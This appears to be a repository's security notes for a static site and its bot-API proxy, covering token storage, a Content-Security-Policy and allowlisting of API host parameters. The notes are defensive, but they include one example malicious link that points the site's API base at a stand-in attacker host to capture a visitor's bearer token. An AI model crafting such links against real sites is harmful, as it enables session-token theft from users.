# Security notes

This repo is the **static site**: HTML, CSS, JS, and one serverless function
(`api/bot-proxy.js`). The bot and its API live in a different process on a
different host. That split is the whole security model, so it is worth being
precise about what is public and what is not.

## The bot's URL is public. Its code is not.

The site has to know where the API is, so the origin is in the frontend on
purpose - `DEFAULT_BASE` in `assets/js/api.js`, `UPSTREAM_ORIGIN` in
`api/bot-proxy.js`, and `knownBotHosts` in `assets/js/shape.js`. Anyone who
opens DevTools sees it.

Knowing an endpoint gives away the **door**, not the **blueprint**: the route
map, the request and response shapes (which `mobile/MOBILE_API_SPEC.md` already
documents), and the ability to call the API directly, bypassing the site. It
does not give away the bot's source, database credentials, the Discord token,
the session signing secret, or the ImgBB key - the last of those stays in the
upload proxy's environment, never in this bundle.

So the defences that matter are on the bot, not in obscurity:

- authenticate and **authorise** every route (a valid token is not a permission)
- rate-limit per session and per IP, especially OTP request and any lookup
- CORS: an explicit allowlist of site origins, never `*` on authenticated routes
- `NODE_ENV=production` so error bodies carry no stack traces
- do not serve `/package.json`, sourcemaps, or `/api/admin/*` without auth

## The session lives in `localStorage`

`assets/js/api.js` keeps the bearer token under `astral:token` and sends it as
`Authorization: Bearer`. The cookie the API also sets is `SameSite=None` on a
third-party origin, which browsers increasingly drop, so the token is the
primary path, not the fallback.

The consequence is honest and worth stating: **any script that runs on this
origin can read the token.** The mitigation is that no script should be able to
run, which is what the CSP below is for - not "hide the token".

## CSP (`vercel.json`)

`Content-Security-Policy` ships on every route:

| directive | value | why |
| --- | --- | --- |
| `script-src` | `'self'` | Every script is a file on this origin, including the pre-paint head script (`assets/js/boot.js`). No `'unsafe-inline'`, so an injected `<script>` has nowhere to run from. |
| `style-src` | `'self' 'unsafe-inline' https://fonts.googleapis.com` | The markup uses `style="--art:url(…)"` and `app.js` sets inline styles, so the exemption is required. It does not allow script execution. |
| `img-src` | `'self' data: blob: https:` | Player art is user-supplied (ImgBB, postimg, Discord CDN) and the bot's `/api/images/*` routes 302 to hosts outside this repo. An `<img>` cannot execute; this can be narrowed to a host list once those redirect targets stop changing. |
| `connect-src` | `'self'` + the API hosts + the two upload-proxy hosts + loopback | Exactly the hosts `api.js` is willing to talk to. |
| `frame-ancestors`, `base-uri`, `object-src`, `form-action` | `'none'` / `'self'` | Clickjacking, `<base>` hijack, plugin content, and form posts to other origins. |

Two house rules follow from `script-src 'self'`, and `scripts/check-frontend.mjs`
enforces both:

1. **No inline `<script>` in `index.html`.** Pre-paint work goes in
   `assets/js/boot.js`, loaded as a classic script in `<head>` so it still
   settles everything before the first paint.
2. **No `on*=` attributes in the markup.** The two behaviours that used them -
   promoting a preloaded font stylesheet, and hiding or removing failed remote
   art - are wired by `data-async-style` and `data-art-probe` in `boot.js`.

### If the CSP breaks something

Keep the header name for a release and watch the console instead:

```json
{ "key": "Content-Security-Policy-Report-Only", "value": "…" }
```

Report-Only never blocks, so violations show up as console errors with the
blocked URL. Fix or allowlist, then rename the key back. Do not "fix" a
violation by adding `'unsafe-inline'` to `script-src` - that reopens the hole
this exists to close.

## `?api=` and `?imgbbProxy=` are allowlisted

Both query parameters came from the URL bar, were used as-is, and were
remembered in `localStorage`. That made a crafted link an attack:
`https://<site>/?api=https://attacker.example` would have had the visitor's next
request - bearer token in the `Authorization` header - posted to that host, and
stored the target for later visits. Same idea for uploads: the ImgBB proxy host
receives whatever the browser uploads.

Both are now validated against a list (`KNOWN_API_HOSTS`, `KNOWN_IMGBB_HOSTS` in
`assets/js/api.js`): https on a known host, or plain http to loopback for a bot
running on the same machine. Anything else is ignored, and a stale copy left in
`localStorage` by an earlier visit is deleted rather than used. A path prefix
(`https://host/bot-v2`) still works; credentials in the URL do not.

`window.ASTRAL_API_BASE` / `window.ASTRAL_IMGBB_PROXY` stay unrestricted by host,
because they are set by code we ship (the mobile bundle's `config.js`), not by a
link. They are still checked for https-or-loopback.

**Adding a deployment host** takes three edits, and the checker fails if you
miss one:

1. `KNOWN_API_HOSTS` in `assets/js/api.js`
2. `connect-src` in `vercel.json`
3. nothing else - `npm test` in `mobile/` proves the override is gated, and
   `node scripts/check-frontend.mjs` proves the two lists agree

## What this repo cannot fix

- **Server-side authorisation.** Every route on the bot must check that the
  session may act on the id in the URL. The site cannot do that for it.
- **Template injection in `app.js`.** The page builds markup with `innerHTML`
  from API data. The CSP means an injected `onerror=` or `javascript:` URL will
  not execute, but the correct fix is still to keep server strings out of the
  HTML string: escape them, or build nodes instead of markup.
- **The token being readable by first-party script.** Moving it to an httpOnly
  cookie needs the API and site on one origin (or a same-site proxy). That is an
  architecture change, not a header.

## Verifying a change

```bash
node scripts/check-frontend.mjs      # CSP, inline-script ban, allowlists, wiring
cd mobile && npm test                # ?api= gating, token handling, mobile bundle
```
